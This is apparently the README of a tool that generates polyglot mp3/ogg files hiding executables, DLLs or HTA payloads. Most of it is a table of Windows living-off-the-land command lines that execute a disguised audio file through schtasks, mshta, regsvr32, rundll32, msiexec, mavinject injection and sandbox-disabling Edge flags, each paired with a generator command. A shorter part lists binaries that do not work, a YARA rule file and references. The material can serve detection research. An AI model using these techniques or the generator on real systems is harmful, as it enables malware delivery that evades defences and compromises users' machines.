# PolygLOtL: polyglot (audio) files using living-off-the-land binary proxy execution techniques

## usage
- build docker image: `./build.sh`
- usage: `./polyglotl.sh [-h] filename {mshta} {append,prepend,split}`
- put input files in `./io/*`
- prepending/appending works for general file types
- split mode is only supported for mshta `audio/mpeg` (`*.mp3`) and `audio/ogg` (`*.ogg`) files

## PoCs
- complete list of executable living-off-the-land binaries, scripts and libraries: https://lolbas-project.github.io/#/execute
- payload is delivered as polyglot audio file (e.g. playable mp3 file), a working proof of concept is provided plus implemented generator:

### execution of payloads delivered via audio files
| polygLOtL execution | mode & references | example generation |
|---|---|---|
| `schtasks /create /tn xxx /tr "cmd.exe /c wt.exe <abs_path>.mp3" /sc once /st 23:59 && schtasks /run /tn xxx && schtasks /delete /tn xxx /f` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Schtasks](https://lolbas-project.github.io/lolbas/Binaries/Schtasks/)]</li><li>[[T1053.005](https://attack.mitre.org/techniques/T1053/005/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-schtasks-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> schtasks` |
| `conhost.exe <path>.mp3` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Bash](https://lolbas-project.github.io/lolbas/Binaries/Conhost/)]</li><li>[[T1202](https://attack.mitre.org/techniques/T1202/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-conhost-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> conhost` |
| `cmd.exe /c "conhost.exe <path>.mp3"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Cmd](https://lolbas-project.github.io/lolbas/Binaries/Cmd/)]</li><li>[[T1202](https://attack.mitre.org/techniques/T1202/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-cmd-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> cmd` |
| `bash.exe -c "cmd.exe /c 'conhost.exe <path>.mp3'"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Bash](https://lolbas-project.github.io/lolbas/Binaries/Bash/)]</li><li>[[T1202](https://attack.mitre.org/techniques/T1202/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-bash-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> bash` |
| `forfiles.exe /p C:\Windows\System32\ /m notepad.exe /c "cmd.exe /c conhost.exe <abs_path>.mp3"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Forfiles](https://lolbas-project.github.io/lolbas/Binaries/Forfiles/)]</li><li>[[T1202](https://attack.mitre.org/techniques/T1202/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-forfiles-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> forfiles` |
| `wt.exe <abs_path>.mp3` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Wt](https://lolbas-project.github.io/lolbas/Binaries/wt/)]</li><li>[[T1202](https://attack.mitre.org/techniques/T1202/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-wt-prep-b140a619.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> wt` |
| `control.exe <path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Control](https://lolbas-project.github.io/lolbas/Binaries/Control/)]</li><li>[[T1218.002](https://attack.mitre.org/techniques/T1218/002/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-control-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> control` |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe <path>.mp3`<br/>`C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /U <path>.mp3` | <ul><li>[[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)]</li><li>[[Bin.Installutil](https://lolbas-project.github.io/lolbas/Binaries/Installutil/)]</li><li>[[T1218.004](https://attack.mitre.org/techniques/T1218/004/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-installutil-prep-6289e674.mp3)]</li><li>UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> installutil` |
| `mshta.exe <abs_path>.mp3` | <ul><li>[[HTA](./docs/plyglt_hta.md)]</li><li>[[Bin.Mshta](https://lolbas-project.github.io/lolbas/Binaries/Mshta/)]</li><li>[[T1218.005](https://attack.mitre.org/techniques/T1218/005/)]</li><li>[[example 1](./io/generated/Sine30s.VBR_polygLOtL-mshta-prep-70e7027c.mp3)]</li><li>[[example 2](./io/generated/Sine30s.VBR_polygLOtL-mshta-appd-9a5b6e37.mp3)]</li><li>[[example 3](./io/generated/Sine30s.VBR_polygLOtL-mshta-splt-94335a57.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> mshta {prep,appd,splt}` |
| `msiexec.exe /y <abs_path>.mp3`<br/>`msiexec.exe /z <abs_path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Msiexec](https://lolbas-project.github.io/lolbas/Binaries/Msiexec/)]</li><li>[[T1218.007](https://attack.mitre.org/techniques/T1218/007/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-msiexec-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> msiexec` |
| `odbcconf.exe /a {REGSVR <abs_path>.mp3}` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Odbcconf](https://lolbas-project.github.io/lolbas/Binaries/Odbcconf/)]</li><li>[[T1218.008](https://attack.mitre.org/techniques/T1218/008/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-odbcconf-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> odbcconf` |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U <path>.mp3` | <ul><li>[[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)]</li><li>[[Bin.Regasm](https://lolbas-project.github.io/lolbas/Binaries/Regasm/)]</li><li>[[T1218.009](https://attack.mitre.org/techniques/T1218/009/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-regasm-prep-6289e674.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> regasm` |
| `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegSvcs.exe <path>.mp3` | <ul><li>[[DLL_DOTNET](./docs/plyglt_dll_dotnet.md)]</li><li>[[Bin.Regsvcs](https://lolbas-project.github.io/lolbas/Binaries/Regsvcs/)]</li><li>[[T1218.009](https://attack.mitre.org/techniques/T1218/009/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-regsvcs-prep-6289e674.mp3)]</li><li>UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> regsvcs` |
| `regsvr32.exe /s <path>.mp3`<br/>`regsvr32.exe /s /u <path>.mp3`<br/>`regsvr32.exe /s /n /i <path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Regsvr32](https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/)]</li><li>[[T1218.010](https://attack.mitre.org/techniques/T1218/010/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-regsvr32-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> regsvr32` |
| `rundll32.exe <path>.mp3,PerformAction` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Rundll32](https://lolbas-project.github.io/lolbas/Binaries/Rundll32/)]</li><li>[[T1218.011](https://attack.mitre.org/techniques/T1218/011/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-rundll32-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> rundll32` |
| `rundll32.exe advpack.dll,RegisterOCX <path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Lib.Advpack](https://lolbas-project.github.io/lolbas/Libraries/Advpack/)]</li><li>[[T1218.011](https://attack.mitre.org/techniques/T1218/011/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-advpack-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> advpack` |
| `rundll32.exe shell32.dll,Control_RunDLL <abs_path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Lib.Shell32](https://lolbas-project.github.io/lolbas/Libraries/Shell32/)]</li><li>[[T1218.011](https://attack.mitre.org/techniques/T1218/011/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-shell32-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> shell32` |
| `mavinject.exe <pid> /INJECTRUNNING <abs_path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Mavinject](https://lolbas-project.github.io/lolbas/Binaries/Mavinject/)]</li><li>[[T1218.013](https://attack.mitre.org/techniques/T1218/013/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-mavinject-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> mavinject` |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --disable-gpu-sandbox --gpu-launcher="<abs_path>.mp3"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.Msedge](https://lolbas-project.github.io/lolbas/Binaries/Msedge/)]</li><li>[[T1218.015](https://attack.mitre.org/techniques/T1218/015/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-msedge-prep-b140a619.mp3)]</li><li>TASKKILL_REQUIRED</li></ul> | `./polyglotl.sh <native_file> msedge` |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge_proxy.exe" --disable-gpu-sandbox --gpu-launcher="<abs_path>.mp3"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.msedge_proxy](https://lolbas-project.github.io/lolbas/Binaries/msedge_proxy/)]</li><li>[[T1218.015](https://attack.mitre.org/techniques/T1218/015/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-msedge_proxy-prep-b140a619.mp3)]</li><li>TASKKILL_REQUIRED</li></ul> | `./polyglotl.sh <native_file> msedge_proxy` |
| `"C:\Program Files (x86)\Microsoft\Edge\Application\136.0.3240.92\msedgewebview2.exe" --no-sandbox --browser-subprocess-path="<abs_path>.mp3"` | <ul><li>[[EXE](./docs/plyglt_exe.md)]</li><li>[[Bin.msedgewebview2](https://lolbas-project.github.io/lolbas/Binaries/msedgewebview2/)]</li><li>[[T1218.015](https://attack.mitre.org/techniques/T1218/015/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-msedgewebview2-prep-b140a619.mp3)]</li><li>TASKKILL_REQUIRED</li></ul> | `./polyglotl.sh <native_file> msedgewebview2` |
| `Register-CimProvider.exe -path <path>.mp3` | <ul><li>[[DLL_CPP](./docs/plyglt_dll_cpp.md)]</li><li>[[Bin.Register-cimprovider](https://lolbas-project.github.io/lolbas/Binaries/Register-cimprovider/)]</li><li>[[T1218](https://attack.mitre.org/techniques/T1218/)]</li><li>[[example](./io/generated/Sine30s.VBR_polygLOtL-registercimprovider-prep-27c9d1ca.mp3)]</li><li>NO_UNBLOCK_REQUIRED</li></ul> | `./polyglotl.sh <native_file> registercimprovider` |

### not applicable
- N_A_ADDITIONAL_FILES. execution requires multiple files
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `Cmstp.exe ` | [N_A_ADDITIONAL_FILES] (`.inf`+`.sct` using `scrobj.dll`) | [[Bin.Cmstp](https://lolbas-project.github.io/lolbas/Binaries/Cmstp/)] |
    | `Infdefaultinstall.exe` | [N_A_ADDITIONAL_FILES] (`.inf`+`.sct` using `scrobj.dll`) | [[Bin.Infdefaultinstall](https://lolbas-project.github.io/lolbas/Binaries/Infdefaultinstall/)] |
    | `Makecab.exe` | [N_A_ADDITIONAL_FILES] (`.ddf`) | [[Bin.Makecab](https://lolbas-project.github.io/lolbas/Binaries/Makecab/)] |
    | `Microsoft.Workflow.Compiler.exe` | [N_A_ADDITIONAL_FILES] (`.ext`) | [[Bin.Microsoft.Workflow.Compiler](https://lolbas-project.github.io/lolbas/Binaries/Microsoft.Workflow.Compiler/)] |
    | `Msbuild.exe` | [N_A_ADDITIONAL_FILES] (`.csproj`) | [[Bin.Msbuild](https://lolbas-project.github.io/lolbas/Binaries/Msbuild/)] |
    | `Msdt.exe` | [N_A_ADDITIONAL_FILES] (`.xml`) | [[Bin.Msdt](https://lolbas-project.github.io/lolbas/Binaries/Msdt/)] |
    | `Pnputil.exe` | [N_A_ADDITIONAL_FILES] (`.inf`) | [[Bin.Pnputil](https://lolbas-project.github.io/lolbas/Binaries/Pnputil/)] |
    | `Desk.cpl` | [N_A_ADDITIONAL_FILES] (`.scr`) | [[Lib.Desk](https://lolbas-project.github.io/lolbas/Libraries/Desk/)] |
    | `Ieadvpack.dll` | [N_A_ADDITIONAL_FILES] (`.inf`+`.sct` using `scrobj.dll`) | [[Lib.Ieadvpack](https://lolbas-project.github.io/lolbas/Libraries/Ieadvpack/)] |
    | `Ieframe.dll` | [N_A_ADDITIONAL_FILES] (`.url`) | [[Lib.Ieframe](https://lolbas-project.github.io/lolbas/Libraries/Ieframe/)] |
    | `Scrobj.dll` | [N_A_ADDITIONAL_FILES] (`.sct` using `scrobj.dll`) | [[details](./docs/XXX_scrobj.dll.md)] |
    | `Setupapi.dll` | [N_A_ADDITIONAL_FILES] (`.inf`+`.sct` using `scrobj.dll`) | [[Lib.Setupapi](https://lolbas-project.github.io/lolbas/Libraries/Setupapi/)] |
    | `Shdocvw.dll` | [N_A_ADDITIONAL_FILES] (`.url`) | [[Lib.Shdocvw](https://lolbas-project.github.io/lolbas/Libraries/Shdocvw/)] |
    | `Syssetup.dll` | [N_A_ADDITIONAL_FILES] (`.inf`+`.sct` using `scrobj.dll`) | [[Lib.Syssetup](https://lolbas-project.github.io/lolbas/Libraries/Syssetup/)] |
- N_A_ADMIN. administrator privileges required
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `Netsh.exe` | [N_A_ADMIN] | [[Bin.Netsh](https://lolbas-project.github.io/lolbas/Binaries/Netsh/)] |
    | `Provlaunch.exe` | [N_A_ADMIN] [N_A_REGISTRY] | [[Bin.Provlaunch](https://lolbas-project.github.io/lolbas/Binaries/Provlaunch/)] |
    | `Ttdinject.exe` | [N_A_ADMIN] | [[Bin.Ttdinject](https://lolbas-project.github.io/lolbas/Binaries/Ttdinject/)] |
    | `Tttracer.exe` | [N_A_ADMIN] | [[Bin.Tttracer](https://lolbas-project.github.io/lolbas/Binaries/Tttracer/)] |
    | `Winget.exe` | [N_A_ADMIN] | [[Bin.Winget](https://lolbas-project.github.io/lolbas/Binaries/Winget/)] |
- N_A_GUI_INTERACTION. (too many) GUI interaction required
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `Hh.exe` | [N_A_GUI_INTERACTION] | [[Bin.Hh](https://lolbas-project.github.io/lolbas/Binaries/Hh/)] [[T1218.001](https://attack.mitre.org/techniques/T1218/001/)] [[details](./docs/XXX_hh.exe.md)] |
    | `Pcwrun.exe` | [N_A_GUI_INTERACTION] | [[Bin.Pcwrun](https://lolbas-project.github.io/lolbas/Binaries/Pcwrun/)] |
    | `Wbemtest.exe` | [N_A_GUI_INTERACTION] | [[Bin.Wbemtest](https://lolbas-project.github.io/lolbas/Binaries/Wbemtest/)] |
- N_A_PLAY_AUDIO. execution will start playback of the polyglot `.mp3`-file instead of executing the datastream
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `Explorer.exe` | [N_A_PLAY_AUDIO] | [[Bin.Explorer](https://lolbas-project.github.io/lolbas/Binaries/Explorer/)] |
    | `Pculua.exe` | [N_A_PLAY_AUDIO] | [[Bin.Pcalua](https://lolbas-project.github.io/lolbas/Binaries/Pcalua/)] |
    | `Scriptrunner.exe` | [N_A_PLAY_AUDIO] | [[Bin.Scriptrunner](https://lolbas-project.github.io/lolbas/Binaries/Scriptrunner/)] |
    | `Wlrmdr.exe` | [N_A_PLAY_AUDIO] | [[Bin.Wlrmdr](https://lolbas-project.github.io/lolbas/Binaries/Wlrmdr/)] |
    | `Pcwutl.dll` | [N_A_PLAY_AUDIO] | [[Lib.Pcwutl](https://lolbas-project.github.io/lolbas/Libraries/Pcwutl/)] |
    | `Url.dll` | [N_A_PLAY_AUDIO] | [[Lib.Url](https://lolbas-project.github.io/lolbas/Libraries/Url/)] |
    | `Zipfldr.dll` | [N_A_PLAY_AUDIO] | [[Lib.Zipfldr](https://lolbas-project.github.io/lolbas/Libraries/Zipfldr/)] |
- N_A_REGISTRY. execution requires a specific registry key setup
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `Atbroker.exe` | [N_A_REGISTRY] | [[Bin.Atbroker](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)] |
    | `Gpscript.exe` | [N_A_REGISTRY] | [[Bin.Gpscript](https://lolbas-project.github.io/lolbas/Binaries/Gpscript/)] |
    | `Mmc.exe` | [N_A_REGISTRY] | [[Bin.Mmc](https://lolbas-project.github.io/lolbas/Binaries/Mmc/)] |
    | `Runonce.exe` | [N_A_REGISTRY] | [[Bin.Runonce](https://lolbas-project.github.io/lolbas/Binaries/Runonce/)] |
    | `Verclsid.exe` | [N_A_REGISTRY] | [[Bin.Verclsid](https://lolbas-project.github.io/lolbas/Binaries/Verclsid/)] |
    | `Wab.exe` | [N_A_REGISTRY] | [[Bin.Wab](https://lolbas-project.github.io/lolbas/Binaries/Wab/)] |
    | `Xwizard.exe` | [N_A_REGISTRY] | [[Bin.Xwizard](https://lolbas-project.github.io/lolbas/Binaries/Xwizard/)] |
- N_A_SPECIFIC_PATH. execution requires a specific file to be placed in a specific location and/or with a specific name
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `AddinUtil.exe` | [N_A_SPECIFIC_PATH] (`Addins.Store`) | [[Bin.Addinutil](https://lolbas-project.github.io/lolbas/Binaries/Addinutil/)] |
    | `CustomShellHost.exe` | [N_A_SPECIFIC_PATH] (`explorer.exe`) | [[Bin.CustomShellHost](https://lolbas-project.github.io/lolbas/Binaries/CustomShellHost/)] |
    | `Extexport.exe` | [N_A_SPECIFIC_PATH] (`mozcrt19.dll`, `mozsqlite3.dll` or `sqlite.dll`) | [[Bin.Extexport](https://lolbas-project.github.io/lolbas/Binaries/Extexport/)] |
    | `Fsutil.exe` | [N_A_SPECIFIC_PATH] (`netsh.exe`) | [[Bin.Fsutil](https://lolbas-project.github.io/lolbas/Binaries/Fsutil/)] |
    | `Ie4uinit.exe` | [N_A_SPECIFIC_PATH] (`ie4uinit.inf`) | [[Bin.Ie4uinit](https://lolbas-project.github.io/lolbas/Binaries/Ie4uinit/)] |
    | `iediagcmd.exe` | [N_A_SPECIFIC_PATH] (`netsh.exe`) | [[Bin.Iediagcmd](https://lolbas-project.github.io/lolbas/Binaries/Iediagcmd/)] |
    | `Msconfig.exe` | [N_A_SPECIFIC_PATH] (`mscfgtlc.xml`) | [[Bin.Msconfig](https://lolbas-project.github.io/lolbas/Binaries/Msconfig/)] |
    | `OfflineScannerShell.exe` | [N_A_SPECIFIC_PATH] (`mpclient.dll`) | [[Bin.OfflineScannerShell](https://lolbas-project.github.io/lolbas/Binaries/OfflineScannerShell/)] |
    | `Setres.exe` | [N_A_SPECIFIC_PATH] (`choice.exe`) | [[Bin.Setres](https://lolbas-project.github.io/lolbas/Binaries/Setres/)] |
    | `Stordiag.exe` | [N_A_SPECIFIC_PATH] (`schtasks.exe` or `powershell.exe`) | [[Bin.Stordiag](https://lolbas-project.github.io/lolbas/Binaries/Stordiag/)] |
    | `Unregmp2.exe` | [N_A_SPECIFIC_PATH] (`wmpnscfg.exe`) | [[Bin.Unregmp2](https://lolbas-project.github.io/lolbas/Binaries/Unregmp2/)] |
    | `WorkFolders.exe` | [N_A_SPECIFIC_PATH] (`control.exe`) | [[Bin.WorkFolders](https://lolbas-project.github.io/lolbas/Binaries/WorkFolders/)] |
- N_A_WIN11. not considered because application is not available on Windows 11 anymore
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `At.exe` | [N_A_WIN11] (until Win7) | [[Bin.At](https://lolbas-project.github.io/lolbas/Binaries/At/)] |
    | `Bitsadmin.exe` | [N_A_WIN11] (until Win10) | [[Bin.Bitsadmin](https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/)] |
    | `Ieexec.exe` | [N_A_WIN11] (until Win10) | [[Bin.Ieexec](https://lolbas-project.github.io/lolbas/Binaries/Ieexec/)] |
    | `Presentationhost.exe ` | [N_A_WIN11] (until Win10) | [[Bin.Presentationhost](https://lolbas-project.github.io/lolbas/Binaries/Presentationhost/)] |
    | `Rasautou.exe` | [N_A_WIN11] (until Win8.1) | [[Bin.Rasautou](https://lolbas-project.github.io/lolbas/Binaries/Rasautou/)] |
    | `Runscripthelper.exe` | [N_A_WIN11] (until Win10) | [[Bin.Runscripthelper](https://lolbas-project.github.io/lolbas/Binaries/Runscripthelper/)] |
    | `SettingSyncHost.exe` | [N_A_WIN11] (until Win10) | [[Bin.SettingSyncHost](https://lolbas-project.github.io/lolbas/Binaries/SettingSyncHost/)] |
    | `ssh.exe` | [N_A_WIN11] (until Win10) | [[Bin.Ssh](https://lolbas-project.github.io/lolbas/Binaries/Ssh/)] |
    | `SyncAppvPublishingServer.exe` | [N_A_WIN11] (until Win10) | [[Bin.Syncappvpublishingserver](https://lolbas-project.github.io/lolbas/Binaries/Syncappvpublishingserver/)] |
    | `Wmic.exe` | [N_A_WIN11] | [[Bin.Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/)] |
    | `Wuauclt.exe` | [N_A_WIN11] (until Win10) | [[Bin.Wuauclt](https://lolbas-project.github.io/lolbas/Binaries/Wuauclt/)] |
- N_A_WINSVR. not considered because application is only available on Windows Server
    | executable | not applicable | reference |
    | --- | --- | --- |
    | `CertOC.exe ` | [N_A_WINSVR] | [[Bin.Certoc](https://lolbas-project.github.io/lolbas/Binaries/Certoc/)] |
    | `Diantz.exe` | [N_A_WINSVR] | [[Bin.Diantz](https://lolbas-project.github.io/lolbas/Binaries/Diantz/)] |
    | `Diskshadow.exe` | [N_A_WINSVR] | [[Bin.Diskshadow](https://lolbas-project.github.io/lolbas/Binaries/Diskshadow/)] |
    | `Dnscmd.exe` | [N_A_WINSVR] | [[Bin.Dnscmd](https://lolbas-project.github.io/lolbas/Binaries/Dnscmd/)] |
- other reasons:
    | executable | not possible using audio files | reference |
    | --- | --- | --- |
    | `Ftp.exe` | executes commands from text file (`.txt`) | [[Bin.Ftp](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)] |
    | `Runexehelper.exe` | specific environment variables/values required | [[Bin.Runexehelper](https://lolbas-project.github.io/lolbas/Binaries/Runexehelper/)] |
    | `Mshtml.dll` | ActiveX unsupported | [[Lib.Mshtml](https://lolbas-project.github.io/lolbas/Libraries/Mshtml/)] |

## YARA rules
- see [[polyglot.yara](./io/polyglot.yara)]

## references
- Identifying and Mitigating Living Off the Land Techniques: https://www.cisa.gov/sites/default/files/2025-03/Joint-Guidance-Identifying-and-Mitigating-LOTL508.pdf
- LOtL database: https://github.com/LOLBAS-Project/LOLBAS
- system binary proxy execution: https://attack.mitre.org/techniques/T1218/
- social engineering toolkit: https://github.com/trustedsec/social-engineer-toolkit
- polyglot detector: https://github.com/Polydet/polydet
- polyglot database: https://github.com/Polydet/polyglot-database
- UAC bypass: https://github.com/hfiref0x/UACME
